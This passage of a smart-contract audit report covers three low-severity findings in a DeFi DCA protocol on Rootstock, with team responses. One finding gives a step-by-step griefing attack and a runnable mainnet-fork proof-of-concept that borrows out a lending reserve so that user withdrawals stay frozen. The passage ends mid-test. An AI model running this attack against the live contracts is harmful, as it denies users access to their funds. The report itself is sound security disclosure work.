    address internal constant A_USDRIF = 0xc96fBD12bE56Dd565b258d243344bCf792A51128; // LAYERBANK_USDRIF_ATOKEN

    function test_thirdPartyFillsSupplyCap_lendingRouteRefusesDeposits() public {
        // Aave v3 ReserveConfiguration: supply cap in whole tokens at bits 116-151.
        uint256 cfg = IPoolCapLike(LB_POOL).getConfiguration(USDRIF);
        uint256 cap = ((cfg >> 116) & ((1 << 36) - 1)) * 1e18;
        assertGt(cap, 0, "live USDRIF reserve has a supply cap");
        emit log_named_decimal_uint("USDRIF supply cap", cap, 18);
        emit log_named_decimal_uint("USDRIF supplied (aToken totalSupply)", IERC20(A_USDRIF).totalSupply(), 18);
        emit log_named_decimal_uint("USDRIF total supply", IERC20(USDRIF).totalSupply(), 18);

        // An existing BitChill lending schedule, opened while there is room.
        _fund(USDRIF, bob, 500e18);
        uint64 bobId = _create(bob, USDRIF, LB, 500e18, 25e18);

        // An unrelated account supplies to LayerBank until the cap refuses more. It keeps its aTokens.
        address stranger = makeAddr("stranger");
        uint256 room = cap - IERC20(A_USDRIF).totalSupply();
        _fund(USDRIF, stranger, room);
        vm.startPrank(stranger);
        IERC20(USDRIF).approve(LB_POOL, room);
        uint256[4] memory chunks = [uint256(50_000e18), 5_000e18, 500e18, 50e18];
        uint256 filled;
        for (uint256 i; i < 4; ++i) {
            for (uint256 j; j < 12; ++j) {
                try IPoolCapLike(LB_POOL).supply(USDRIF, chunks[i], stranger, 0) {
                    filled += chunks[i];
                } catch {
                    break;
                }
            }
        }
        vm.stopPrank();
        emit log_named_decimal_uint("supplied by a third party to reach the cap", filled, 18);
        assertApproxEqAbs(IERC20(A_USDRIF).balanceOf(stranger), filled, 2, "the supplier keeps its position");

        // A new BitChill schedule and a top-up deposit on the USDRIF LayerBank route both revert.
        _fund(USDRIF, alice, 200e18);
        vm.startPrank(alice);
        IERC20(USDRIF).approve(usdrifLb, 100e18);
        vm.expectRevert(bytes("51")); // Aave SUPPLY_CAP_EXCEEDED
        dcaManager.createDcaSchedule(USDRIF, 100e18, 25e18, PERIOD, LB);
        vm.stopPrank();
        _fund(USDRIF, bob, 100e18);
        vm.startPrank(bob);
        IERC20(USDRIF).approve(usdrifLb, 100e18);
        vm.expectRevert(bytes("51"));
        dcaManager.depositToken(USDRIF, bobId, 100e18);
        vm.stopPrank();

        // The idle route for the same token still accepts deposits.
        vm.startPrank(alice);
        IERC20(USDRIF).approve(usdrifIdle, 100e18);
        dcaManager.createDcaSchedule(USDRIF, 100e18, 25e18, PERIOD, IDLE);
        vm.stopPrank();

        // The existing lending position still exits in full.
        uint256 before = IERC20(USDRIF).balanceOf(bob);
        vm.prank(bob);
        dcaManager.withdrawToken(USDRIF, bobId, type(uint256).max);
        assertGe(IERC20(USDRIF).balanceOf(bob) - before + 2, 500e18, "exit blocked or short");
    }
}
```

## Recommendation

There is no in-contract way to make the venue accept the deposit. State the dependency in `AUDIT_GUIDE.md` next to the external-availability assumption: a LayerBank supply cap that anyone can fill closes a lending route to new deposits, and the idle route is the fallback. Optionally, have the front end and bot read the reserve's free cap room before submitting a LayerBank deposit, so users get a clear message instead of error `51`.

## Team Response

Acknowledged. There is no contract change: BitChill cannot make the lending market accept a supply over its cap, and the idle route for the same token stays open. Existing positions keep their purchases, withdrawals and share withdrawals.

Documented in `2164e5ad` (PR #198). The external assumptions in `AUDIT_GUIDE.md` now cover deposit refusal by the lending market. The front end will simulate deposits before submitting them and explain a supply-cap refusal (error `51`) with a pointer to the idle route; that work is tracked in front-end#63.

PR #206 (`8cf01e68`) adds the cause to `AUDIT_GUIDE.md`: the supply cap covers the whole reserve, so any supplier can use up the room a BitChill deposit needs.

# [L-05] A LayerBank withdrawal can revert when the pool holds the full requested amount

## Severity

Low

## Location

`LayerBankHandler.sol#L92-L95`, `LayerBankHandler.sol#L123-L130`, `LendingHandler.sol#L164-L178`

## Summary

A fully backed LayerBank principal withdrawal can revert even when the reserve holds enough USDT0 to pay the requested amount. `LendingHandler` rounds the request up to a scaled share debit. `LayerBankHandler` then calculates how much underlying it must withdraw to burn exactly that many shares. At a liquidity index of 1.10 RAY, a request for 50 USDT0 becomes a pool withdrawal for 50.000001 USDT0 and reverts when the reserve holds exactly 50 USDT0.

## Description

1. **The handler rounds the requested amount up to a scaled share debit.** `DcaManager._withdrawToken()` deducts the requested amount from the schedule and forwards it to the lending handler. When the position fully backs the request, `LendingHandler._withdrawToken()` passes it unchanged to `_redeemShares()`. There, `_stablecoinToShares()` uses `Math.ceilDiv`, so any fractional share increases the target to the next whole scaled share.

```solidity
function _stablecoinToShares(uint256 stablecoinAmount, uint256 exchangeRate)
    internal
    view
    returns (uint256 sharesAmount)
{
    sharesAmount = Math.ceilDiv(stablecoinAmount * i_exchangeRateDecimals, exchangeRate);
}
```

2. **The adapter converts the share debit back into a cash request.** `_sharesToStablecoin()` uses integer division to floor the result of `sharesAmount * exchangeRate / i_exchangeRateDecimals`. If the resulting cash amount would burn fewer shares than the target, the adapter adds one base unit of underlying.

```solidity
function _underlyingForExactScaledBurn(uint256 sharesAmount, uint256 index) private view returns (uint256 amount) {
    amount = _sharesToStablecoin(sharesAmount, index);
    if (_rayDiv(amount, index) < sharesAmount) {
        unchecked {
            ++amount;
        }
    }
}
```

The comparison uses `_rayDiv()` to predict LayerBank's half up burn. Adding `index / 2` before integer division rounds the scaled result to the nearest share. When this result is below the target selected by `Math.ceilDiv`, the `++amount` branch in the preceding snippet runs.

```solidity
/// @dev Aave WadRayMath.rayDiv (round nearest).
function _rayDiv(uint256 a, uint256 index) private pure returns (uint256) {
    return (a * EXCHANGE_RATE_DECIMALS + index / 2) / index;
}
```

3. **The pool receives the recomputed amount.** `_protocolRedeem()` passes `amountOut` directly to `i_pool.withdraw()`. When that amount exceeds the available aToken cash, LayerBank reverts. If the reserve holds exactly the caller's requested amount, an extra base unit introduced by the conversion is enough to cause the revert.

```solidity
function _protocolRedeem(uint256 sharesAmount, uint256 exchangeRate) internal override {
    uint256 amountOut = _underlyingForExactScaledBurn(sharesAmount, exchangeRate);
    i_pool.withdraw(address(i_stablecoin), amountOut, address(this));
}
```

## Step-by-step scenario

Assume an active USDT0 reserve, a liquidity index of 1.10 RAY, and a schedule with at least 50 USDT0 of principal and sufficient booked shares. USDT0 has six decimals.

The adapter defines `RAY = 10^27` with `uint256 public constant EXCHANGE_RATE_DECIMALS = 1e27;`. Use `index = 1.10 × RAY = 11 × 10^26`. At this index, `RAY / index = 10/11` and `index / RAY = 11/10`. Amounts in the calculations below are USDT0 base units.

1. **Convert the request to scaled shares.** `LendingHandler._stablecoinToShares()` selects the share debit with the following Solidity statement.

```solidity
sharesAmount = Math.ceilDiv(stablecoinAmount * i_exchangeRateDecimals, exchangeRate);
```

```solidity
amount = 50 × 10^6 = 50,000,000
shares = ceil(50,000,000 × 10/11)
       = ceil(500,000,000 / 11)
       = 45,454,546
```

2. **Calculate the pool request.** `_sharesToStablecoin()` floors the underlying value through integer division.

```solidity
stablecoinAmount = sharesAmount * exchangeRate / i_exchangeRateDecimals;
```

`_rayDiv()` mirrors LayerBank's half up burn calculation. Its return expression simplifies to `floor(amount × 10/11 + 1/2)` at this index.

```solidity
return (a * EXCHANGE_RATE_DECIMALS + index / 2) / index;
```

`_underlyingForExactScaledBurn()` adds one base unit when the floored amount would burn fewer shares than the selected debit.

```solidity
amount = _sharesToStablecoin(sharesAmount, index);
if (_rayDiv(amount, index) < sharesAmount) {
    unchecked {
        ++amount;
    }
}
```

```solidity
floor amount = floor(45,454,546 × 11/10)
             = floor(50,000,000.6)
             = 50,000,000

burn at floor amount = floor(50,000,000 × 10/11 + 1/2)
                     = floor(1,000,000,011 / 22)
                     = 45,454,545

45,454,545 < 45,454,546, so the adapter adds one base unit.
pool request = 50,000,000 + 1 = 50,000,001
burn at pool request = floor(1,000,000,031 / 22) = 45,454,546
```

3. **Compare against available cash.** `LayerBankHandler._protocolRedeem()` passes the computed amount to the pool.

```solidity
uint256 amountOut = _underlyingForExactScaledBurn(sharesAmount, exchangeRate);
i_pool.withdraw(address(i_stablecoin), amountOut, address(this));
```

A withdrawal above available aToken cash reverts. The 50,000,001 unit pool request exceeds the 50,000,000 unit cash balance by one base unit and reverts. The adjacent request of 49.999999 USDT0 uses the same ceiling, floor, and half up calculations from steps 1 and 2.

```solidity
shares = ceil(49,999,999 × 10/11) = 45,454,545
floor amount = floor(45,454,545 × 11/10) = floor(49,999,999.5) = 49,999,999
burn at floor amount = floor(49,999,999 × 10/11 + 1/2)
                     = floor(999,999,991 / 22)
                     = 45,454,545
```

The burn matches the selected shares, so the adapter requests 49,999,999 units. That amount fits the 50,000,000 unit reserve.

## Impact

- A valid principal withdrawal reverts at the reserve cash boundary, costing the user a failed transaction fee and requiring a retry.
- The revert rolls back the schedule and share debits. In the example, a request one base unit smaller can withdraw 49.999999 USDT0 and leaves the remaining base unit booked as principal.

## Recommendation

For LayerBank principal withdrawals denominated in underlying, calculate the expected scaled share burn using the pool's half up rule and pass the share backed withdrawal amount directly to the pool. Require a positive expected burn within the user's booked shares, verify the measured share decrease against that expectation, and settle using the measured stablecoin proceeds. Preserve exact share redemption for callers that specify a share quantity.

## Team Response

Acknowledged.

The arithmetic is right. We acknowledge it and will not change the code.

LayerBank offers no share-denominated withdrawal, so the adapter converts the user's rounded-up share debit back into an underlying amount that burns exactly those shares. At a liquidity index below 2 RAY, that amount is at most one token base unit above the request (0.000001 USDT0). It changes the outcome only when the reserve's available cash equals the requested amount exactly. With one base unit less, the request fails anyway under the accepted illiquidity assumption. The revert is atomic, and a slightly smaller request succeeds.

# [L-06] The protected window can be re-armed in its own unlock block, so users are never guaranteed a block to exit

## Severity

Low

## Location

`DcaManager.sol#L370-L381`, `DcaManager.sol#L485-L487`, `DcaManager.sol#L513-L518`, `DcaManager.sol#L82-L85`

## Affected code

- `src/DcaManager.sol:370-381`: `activateProtectedPurchaseWindow`. The check at `:372` refuses only while `block.number < s_userMutationsAllowedFromBlock`.
- `src/DcaManager.sol:485-487`: `canActivateProtectedPurchaseWindow` returns `block.number >= s_userMutationsAllowedFromBlock`.
- `src/DcaManager.sol:513-518`: `_requireUserMutationsAllowed`, the gate on user calls. It uses the same `<` test (`:515`).
- `src/DcaManager.sol:61`: one global `s_userMutationsAllowedFromBlock` slot for every token and route.
- `src/DcaManager.sol:82-85`: the `whenUserMutationsAllowed` modifier. It is applied at `:185`, `:200`, `:214`, `:227`, `:254`, `:268`, `:313` and `:335`, covering pause, edit, delete, `withdrawToken`, `withdrawTokenAndInterest` and `withdrawLendingShares`.
- `src/layerbank/LayerBankHandler.sol:94`: `i_pool.withdraw(...)`, reached from `src/LendingHandler.sol:215`. With the DOC reserve borrowed out, this call panics with `Panic(0x11)`.

## Summary

Activation and the user-call gate use the same test against the same block number. In the unlock block, a re-activation and a user's exit are therefore both legal, and transaction order alone decides which one runs. R66 lets the swapper re-arm "immediately" after a window expires whenever a protected purchase failed. Anyone with collateral can make every DOC-lending batch fail by borrowing out LayerBank's DOC reserve. A bot that re-arms as the first transaction of each unlock block then freezes every guarded user call, on every route, for as long as the batches keep failing.

## Root cause

```solidity
// src/DcaManager.sol:370-381
function activateProtectedPurchaseWindow() external override onlySwapper {
    uint256 userMutationsAllowedFromBlock = s_userMutationsAllowedFromBlock;
    if (block.number < userMutationsAllowedFromBlock) {   // false again in the unlock block
        revert DcaManager__ProtectedPurchaseWindowStillActive(userMutationsAllowedFromBlock);
    }
    unchecked {
        userMutationsAllowedFromBlock = block.number + PROTECTED_PURCHASE_WINDOW_BLOCKS;
    }
    s_userMutationsAllowedFromBlock = userMutationsAllowedFromBlock;
    emit DcaManager__ProtectedPurchaseWindowActivated(msg.sender, userMutationsAllowedFromBlock);
}

// src/DcaManager.sol:485-487
function canActivateProtectedPurchaseWindow() external view override returns (bool) {
    return block.number >= s_userMutationsAllowedFromBlock;
}

// src/DcaManager.sol:513-518
function _requireUserMutationsAllowed() private view {
    uint256 userMutationsAllowedFromBlock = s_userMutationsAllowedFromBlock;
    if (block.number < userMutationsAllowedFromBlock) {   // same test: the unlock block is a race
        revert DcaManager__UserMutationsLocked(userMutationsAllowedFromBlock);
    }
}
```

A window opened in block `N` sets the unlock block to `N + 5`. A user call in block `b` succeeds only if `b >= N + 5` and no activation is ordered before it in block `b`. The code never reserves a block for users. If the bot's next activation lands in block `N + 5 + d`, the share of blocks that are locked is `5 / (5 + d)`. At `d = 0` every block is locked, and a user gets out only by being ordered ahead of the activation inside the unlock block.

## Attack path

1. The bot is in protected-window mode. R66's trigger is a same-block edit of a row ahead of the batch. The attacker triggers it with its own small rows by pausing one, deleting one and draining one. Each of these reverts names the row (R66:7-11).
2. The attacker supplies collateral to LayerBank (25,000 USDT0 in the PoC) and borrows the DOC reserve down to 1 DOC of free cash.
3. The bot activates a window in block `N`. All eight guarded user calls now revert with `DcaManager__UserMutationsLocked` until `N + 5`.
4. In `N + 1` the bot sends its protected DOC-lending batch. `Pool.withdraw` panics with `Panic(0x11)`. The revert names no schedule, so R66's "drop the named row and retry" cure does not apply.
5. R66:45-46 says that after such a failure the swapper "waits for the window to expire and may activate again", and R66:130 says it may do so "immediately". The bot re-arms as the first transaction of block `N + 5`.
6. Steps 3-5 repeat. Every user exit is refused, on every token and route, because the lock is one global slot.

A cheaper variant needs no held borrow at all. In block `N + 1` the attacker borrows with a gas price above the bot's batch and repays with a gas price below it. The batch reverts and the attacker pays 0 interest.

## Why existing defences do not stop it

- **"The bot simulates."** R66:29-33 orders the flow as: activate, wait for inclusion, then refresh and simulate, then purchase. A failed simulation comes after the lock and cannot undo it. A bot that checks free cash before activating is beaten by a just-in-time borrower, who repays before the check and borrows again once the activation is included. The `AUDIT_GUIDE.md:264` rule ("the bot must simulate actual gross funding") has the same gap.
- **"The bot preflights with `canActivateProtectedPurchaseWindow()`"** (R66:213-214). The view returns `true` in the unlock block itself, so it permits exactly the re-arm that freezes users. The team's own unit test re-arms in the unlock block: `testActivationCannotBeExtendedWhileLiveButCanReopenAfterExpiry` does `vm.roll(allowedFromBlock)` and then activates (`test/unit/ProtectedPurchaseWindowTest.t.sol:110-113`). A bot that calls the view through `eth_call` at the `latest` tag happens to land one block later. A read-only check on Rootstock mainnet showed that `latest` runs with `block.number` equal to the head and `pending` with the head plus one. No BitChill document says which tag to use, and a `pending` preflight or a timed send lands in the unlock block.
- **"A user can outbid the bot."** Even with a one-block bot delay, a user who also waits on `latest` first sees the lock clear at the same head as the bot. Both then target the same block. The rskj reference client (VETIVER-9.0.4) orders transactions with `PendingState.sortByPriceTakingIntoAccountSenderAndNonce` (`PendingState.java:132-190`): nonce order within a sender, then a max-heap on gas price across senders. Under RSKIP252, `MinerUtils.filterTransactions` drops any transaction priced above 100 times the block's minimum gas price (`MinerUtils.java:179`, `TxGasPriceCap.java`). That cap was about 2.37 gwei at mainnet block 9431700. Both sides can bid the cap, and at equal prices the heap order is unspecified. Neither side can buy a guaranteed lead.
- **`revokeSwapper`** ends future windows but does not close a live one. It only flips a flag (`src/OperationsAdmin.sol:140-143`), and nothing else writes `:61`. Revoking also stops all purchases, so it is an incident response, not a defence.

## Impact

- While the bot re-arms first in each unlock block, no user on any token or route can pause, edit, delete, withdraw stablecoin, withdraw interest or withdraw lending shares. In the PoC, 120 of 120 exit attempts on three routes were refused over 6 windows. That is 30 blocks, about 12 minutes at Rootstock's roughly 24-second blocks (R66:37-39).
- The in-kind exit `withdrawLendingShares` is frozen too. It is the only exit that still works on a lending route with no free cash.
- There is no on-chain upper bound. The freeze lasts as long as the batches fail and the bot keeps re-arming and winning order.
- Nothing is lost. Booked balances stay intact (the USDT0 victim is still booked 1,000 USDT0), and `withdrawAllAccumulatedRbtc` is not guarded (`src/DcaManager.sol:353`).

|  | Value |
| --- | --- |
| Delay per 6 windows (PoC) | 30 blocks, about 12 minutes; repeats without limit |
| Cost, same-block borrow and repay | 0 interest; gas for 2 transactions per 5 blocks |
| Cost, borrow held 4 of 5 blocks | 5.83 DOC per day (measured; matches B·r·t/365d) |
| Cost, borrow held throughout | 7.28 DOC per day at the fork block (0.0607 DOC per 720 s measured) |
| Capital | 13,291 DOC borrowed against 25,000 USDT0 collateral, fully recoverable |

## Proof of concept

Save the file below as `test/audit/L01_WindowRearmFreeze.t.sol` in the repository at `c53ca0e` and run:

```bash
git submodule update --init lib/openzeppelin-contracts lib/forge-std
forge test --match-path test/audit/L01_WindowRearmFreeze.t.sol -vv \
  --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778
```

- The file needs only `forge-std`, OpenZeppelin and `src/`. It uses the repository's own `foundry.toml` (no `remappings.txt` is needed). It does not read `SWAP_TYPE` or `LENDING_PROTOCOL`, so the Makefile lane variables are not needed.
- Every external contract is live at the fork block: LayerBank Pool, aDOC, DOC, USDT0, MoC, SwapRouter02, WRBTC and the MoC oracle. BitChill contracts are deployed from `src/`. Only the off-chain bot is modelled.
- Newer Foundry builds print a deprecation note for `vm.snapshot()` and `vm.revertTo()`. The repository's forge-std (1.7.6) does not yet have the replacements.

Tests:

- `test_borrowOutAndRearmingBot_freezeEveryExit`: the main harm test. The borrow is held, every batch fails with `Panic(0x11)`, and the bot re-arms first in each unlock block. Every exit attempt on three routes reverts with `DcaManager__UserMutationsLocked`, and the victims' token balances stay 0.
- `test_sameBlockBorrowRepay_zeroInterest_everyExitRefused`: borrow ahead of the batch, repay after it, in the same block. 0 interest, and every exit is refused.
- `test_heldBorrow_interestMatchesFormula`: the borrow is held 4 of every 5 blocks. Measured interest equals B·r·t/365d within 1%.
- `test_control_noBorrow_batchBuysAndVictimsExit`: with no borrow, the batch buys rBTC and the victims exit at the unlock block.
- `test_control_noRearmingBot_victimsExit`: with the borrow held but no re-arm, the victims exit at the unlock block.
- `test_fix_oneBlockGap_victimsExit`: the fix. The attack is unchanged, but the bot activates only from `unlock + 1`, and the victims exit in every unlock block. The two functions are not `virtual` and the slot is `private`, so a harness cannot override them. The test therefore models the fix by having the bot honour the gap, which is what the on-chain fix would enforce.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

/**
 * Protected window re-armed in its own unlock block: exits frozen while the bot is ordered first.
 *
 * Place at test/audit/L01_WindowRearmFreeze.t.sol and run on a Rootstock mainnet fork:
 *   forge test --match-path test/audit/L01_WindowRearmFreeze.t.sol -vv \
 *     --fork-url "$RSK_MAINNET_RPC_URL" --fork-block-number 9418778
 *
 * Everything is live at the fork block (LayerBank Pool, aDOC, DOC, USDT0, MoC, SwapRouter02, WRBTC,
 * MoC BTC/USD oracle). BitChill contracts are deployed from src/. Only the off-chain bot is modelled:
 * it re-arms at expiry after a failed protected purchase (R66:45-46, R66:130), as the first
 * transaction of the unlock block.
 */
import {Test, console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {OperationsAdmin} from "src/OperationsAdmin.sol";
import {DcaManager} from "src/DcaManager.sol";
import {IDcaManager} from "src/interfaces/IDcaManager.sol";
import {IdleDocHandlerMoc} from "src/idle/IdleDocHandlerMoc.sol";
import {LayerBankDocHandlerMoc} from "src/layerbank/LayerBankDocHandlerMoc.sol";
import {IdleHandlerDex} from "src/idle/IdleHandlerDex.sol";
import {IPurchaseUniswap} from "src/interfaces/IPurchaseUniswap.sol";
import {IPurchaseFees} from "src/interfaces/IPurchaseFees.sol";
import {IWRBTC} from "src/interfaces/IWRBTC.sol";
import {IUniswapV3SwapRouter} from "src/interfaces/IUniswapV3SwapRouter.sol";
import {ICoinPairPrice} from "src/interfaces/ICoinPairPrice.sol";

interface ILayerBankPoolLite {
    function supply(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;
    function repay(address asset, uint256 amount, uint256 interestRateMode, address onBehalfOf)
        external
        returns (uint256);
    function getVirtualUnderlyingBalance(address asset) external view returns (uint128);
}

contract L01_WindowRearmFreeze is Test {
    // Rootstock mainnet
    address constant DOC = 0xe700691dA7b9851F2F35f8b8182c69c53CcaD9Db;
    address constant USDT0 = 0x779Ded0c9e1022225f8E0630b35a9b54bE713736;
    address constant WRBTC = 0x542fDA317318eBF1d3DEAf76E0b632741A7e677d;
    address constant MOC_PROXY = 0xf773B590aF754D597770937Fa8ea7AbDf2668370;
    address constant MOC_ORACLE = 0xe2927A0620b82A66D67F678FC9b826B0E01B1bFD;
    address constant ROUTER = 0x0B14ff67f0014046b4b99057Aec4509640b3947A;
    address constant A_DOC = 0x3F04280C66314b78E9712A41BF8C1A214460cAa2;
    address constant LB_POOL = 0x526D06c65777eA6D56d7a1Dd47cD79230dDf72E9;

    uint256 constant IDLE = 0;
    uint256 constant LB = 1;
    uint256 constant WINDOW = 5; // DcaManager.PROTECTED_PURCHASE_WINDOW_BLOCKS
    uint256 constant CYCLES = 6;
    uint256 constant BLOCK_TIME = 24; // seconds, per R66:37-39
    uint256 constant MOC_SAFE_GAS_PRICE = 20_000_000; // below MoC maxGasPrice at this block

    address owner = makeAddr("owner");
    address swapper = makeAddr("swapper");
    address feeCollector = makeAddr("feeCollector");
    address attacker = makeAddr("attacker");

    // Victims on three routes. One global lock covers all of them.
    address vLendU = makeAddr("victimDocLending");
    address vLend2U = makeAddr("victimDocLending2");
    address vIdleU = makeAddr("victimDocIdle");
    address vUsdt0U = makeAddr("victimUsdt0Idle");

    OperationsAdmin ops;
    IDcaManager dca;
    LayerBankDocHandlerMoc docLb;
    address docDebtToken;

    uint64 vLend;
    uint64 vLend2;
    uint64 vIdle;
    uint64 vUsdt0;
    uint64 a1;
    uint64 a2;
    uint64 a3;

    uint256 refused;
    uint256 attempts;

    function setUp() public {
        require(WRBTC.code.length > 0, "run on a Rootstock mainnet fork at block 9418778");
        vm.txGasPrice(MOC_SAFE_GAS_PRICE);

        vm.startPrank(owner);
        ops = new OperationsAdmin(owner);
        dca = IDcaManager(address(new DcaManager(address(ops), 1 days, 10, owner)));
        dca.setTokenMinPurchaseAmount(DOC, 25 ether);
        dca.setTokenMinPurchaseAmount(USDT0, 25e6);
        ops.registerRoute(LB, true);
        ops.addSwapper(swapper);

        IPurchaseFees.FeeSettings memory fee18 =
            IPurchaseFees.FeeSettings({minFeeRate: 20, maxFeeRate: 100, feePurchaseLowerBound: 250 ether});
        IPurchaseFees.FeeSettings memory fee6 =
            IPurchaseFees.FeeSettings({minFeeRate: 20, maxFeeRate: 100, feePurchaseLowerBound: 250e6});

        IdleDocHandlerMoc docIdle = new IdleDocHandlerMoc(address(dca), DOC, feeCollector, MOC_PROXY, fee18, owner);
        docLb = new LayerBankDocHandlerMoc(address(dca), DOC, A_DOC, feeCollector, MOC_PROXY, fee18, owner);
        IdleHandlerDex usdt0Idle =
            new IdleHandlerDex(address(dca), USDT0, _usdt0Uniswap(), feeCollector, fee6, 0.97 ether, 0.95 ether, owner);
        ops.assignHandler(DOC, IDLE, address(docIdle));
        ops.assignHandler(DOC, LB, address(docLb));
        ops.assignHandler(USDT0, IDLE, address(usdt0Idle));
        vm.stopPrank();

        // LayerBank (Aave v3 layout) getReserveData word 10 = variable debt token.
        (bool ok, bytes memory rd) = LB_POOL.staticcall(abi.encodeWithSignature("getReserveData(address)", DOC));
        require(ok, "getReserveData");
        address debt;
        assembly {
            debt := mload(add(rd, add(0x20, mul(10, 0x20))))
        }
        docDebtToken = debt;

        vLend = _create(vLendU, DOC, 1_000 ether, 100 ether, LB);
        vLend2 = _create(vLend2U, DOC, 1_000 ether, 100 ether, LB);
        vIdle = _create(vIdleU, DOC, 1_000 ether, 100 ether, IDLE);
        vUsdt0 = _create(vUsdt0U, USDT0, 1_000e6, 100e6, IDLE);
        // Attacker's own small rows, used only to push the bot into window mode.
        a1 = _create(attacker, DOC, 100 ether, 25 ether, LB);
        a2 = _create(attacker, DOC, 100 ether, 25 ether, LB);
        a3 = _create(attacker, DOC, 100 ether, 25 ether, LB);
    }

    /*//////////////////////////////////////////////////////////////
                              TESTS
    //////////////////////////////////////////////////////////////*/

    /// @notice Main: the attacker borrows out the LayerBank DOC reserve and holds it. Every protected batch
    ///         fails with Panic(0x11), the bot re-arms in each unlock block, and every victim exit is refused
    ///         for 6 windows. The victims receive nothing.
    function test_borrowOutAndRearmingBot_freezeEveryExit() public {
        _pushBotIntoWindowMode();
        uint256 borrowed = _borrowOutReserve();
        uint256 debt0 = IERC20(docDebtToken).balanceOf(attacker);
        uint256 b0 = block.number;
        uint256 t0 = block.timestamp;

        uint256 failed;
        for (uint256 c; c < CYCLES; ++c) {
            uint256 unlock = _botActivatesFirstInBlock();
            _victimsTryToExit(); // ordered after the activation in the same block
            _nextBlock();
            if (!_botBatchFailsOnEmptyReserve()) revert("batch should fail");
            ++failed;
            _victimsTryEveryBlockUntil(unlock);
        }

        assertEq(failed, CYCLES, "every protected batch failed on the empty reserve");
        assertEq(attempts, 4 * WINDOW * CYCLES, "victims tried in every block");
        assertEq(refused, attempts, "every exit refused with UserMutationsLocked");
        _assertVictimsGotNothing();

        console2.log("DOC borrowed (wei)", borrowed);
        console2.log("blocks frozen", block.number - b0);
        console2.log("seconds frozen (24 s blocks)", block.timestamp - t0);
        console2.log("victim exit attempts refused", refused, "of", attempts);
        uint256 debt1 = IERC20(docDebtToken).balanceOf(attacker);
        console2.log("attacker interest over the freeze (DOC wei)", debt1 - debt0);
    }

    /// @notice Same-block sandwich: in the block after activation the attacker borrows ahead of the bot's
    ///         batch and repays right after it. The batch reverts on-chain, interest paid is 0, and every
    ///         victim exit is refused.
    function test_sameBlockBorrowRepay_zeroInterest_everyExitRefused() public {
        _pushBotIntoWindowMode();
        _supplyCollateral();
        uint256 interest;
        for (uint256 c; c < CYCLES; ++c) {
            uint256 unlock = _botActivatesFirstInBlock();
            _victimsTryToExit();
            _nextBlock();
            uint256 amt = _borrow(); // ordered ahead of the batch
            assertTrue(_botBatchFailsOnEmptyReserve(), "batch reverts on the empty reserve");
            interest += _repayAll() - amt; // same block: held 0 seconds
            _victimsTryEveryBlockUntil(unlock);
        }
        console2.log("interest paid over 6 cycles (DOC wei)", interest);
        console2.log("victim exit attempts refused", refused, "of", attempts);
        assertLe(interest, CYCLES, "no interest: at most 1 wei of rounding per cycle");
        assertEq(attempts, 4 * WINDOW * CYCLES);
        assertEq(refused, attempts, "every exit refused");
        _assertVictimsGotNothing();
    }

    /// @notice Strict hold: the borrow is held from the activation block to the last locked block (4 of 5
    ///         blocks). The measured interest equals B * r * t / 365 days within 1%.
    function test_heldBorrow_interestMatchesFormula() public {
        _pushBotIntoWindowMode();
        _supplyCollateral();
        IDcaManager.Batch memory b = _batch();
        uint256 interest;
        uint256 expected;
        uint256 held;
        uint256 rateRay;
        uint256 t0 = block.timestamp;
        for (uint256 c; c < CYCLES; ++c) {
            uint256 unlock = _botActivatesFirstInBlock();
            uint256 amt = _borrow();
            rateRay = _docBorrowRateRay();
            uint256 tBorrow = block.timestamp;
            _victimsTryToExit();
            _nextBlock();
            assertTrue(_simulationFailsOnEmptyReserve(b), "batch cannot fill while the borrow is held");
            _victimsTryEveryBlockUntil(unlock - 1);
            _victimsTryToExit();
            uint256 paid = _repayAll(); // last locked block
            uint256 h = block.timestamp - tBorrow;
            interest += paid - amt;
            expected += amt * rateRay / 1e27 * h / 365 days;
            held += h;
            _nextBlock();
        }
        uint256 elapsed = block.timestamp - t0;
        console2.log("borrow rate at full utilization (bps/yr)", rateRay / 1e23);
        console2.log("seconds held / elapsed", held, elapsed);
        console2.log("interest paid (DOC wei)", interest);
        console2.log("formula B*r*t/365d (DOC wei)", expected);
        console2.log("cost per day (DOC wei)", interest * 1 days / elapsed);
        assertApproxEqRel(interest, expected, 0.01e18, "measured interest == B*r*t/365d");
        assertApproxEqRel(held * 1e18 / elapsed, 0.8e18, 0.01e18, "held 4 of every 5 blocks");
        assertEq(refused, attempts, "every exit refused");
        _assertVictimsGotNothing();
    }

    /// @notice Control: no borrow. The protected batch buys rBTC, the bot has nothing to retry, and the
    ///         victims exit at the unlock block.
    function test_control_noBorrow_batchBuysAndVictimsExit() public {
        _pushBotIntoWindowMode();
        uint256 unlock = _botActivatesFirstInBlock();
        _nextBlock();
        (bool bought,) = _tryBatch(_batch());
        assertTrue(bought, "batch buys rBTC");
        assertGt(docLb.getAccumulatedRbtcBalance(vLendU), 0, "the victim's row bought rBTC");
        _rollTo(unlock); // bot does not re-arm
        _assertVictimsExitNow(899 ether); // one 100 DOC purchase was taken
    }

    /// @notice Control: borrow held, but the bot does not re-arm after a failure that names no schedule.
    ///         The victims exit at the unlock block.
    function test_control_noRearmingBot_victimsExit() public {
        _pushBotIntoWindowMode();
        _borrowOutReserve();
        uint256 unlock = _botActivatesFirstInBlock();
        _nextBlock();
        assertTrue(_botBatchFailsOnEmptyReserve(), "batch fails");
        _rollTo(unlock); // bot stays idle
        _assertVictimsExitNow(999 ether);
    }

    /// @notice Fix: a one-block gap after every window. activateProtectedPurchaseWindow and
    ///         canActivateProtectedPurchaseWindow are not virtual and the slot is private, so a harness cannot
    ///         override them. The fix is modelled here by the bot activating only once
    ///         block.number >= unlock + 1, which is exactly what the on-chain fix would enforce. The attack is
    ///         unchanged (borrow held, every batch fails, the bot re-arms every cycle), yet the victims exit
    ///         in each unlock block.
    function test_fix_oneBlockGap_victimsExit() public {
        _pushBotIntoWindowMode();
        _borrowOutReserve();
        uint256 failed;
        uint256 usdt0Exits;
        for (uint256 c; c < CYCLES; ++c) {
            uint256 unlock = _botActivatesFirstInBlock();
            _victimsTryToExit();
            _nextBlock();
            if (_botBatchFailsOnEmptyReserve()) ++failed;
            _victimsTryEveryBlockUntil(unlock);
            assertEq(refused, attempts, "the window itself still protects the batch");

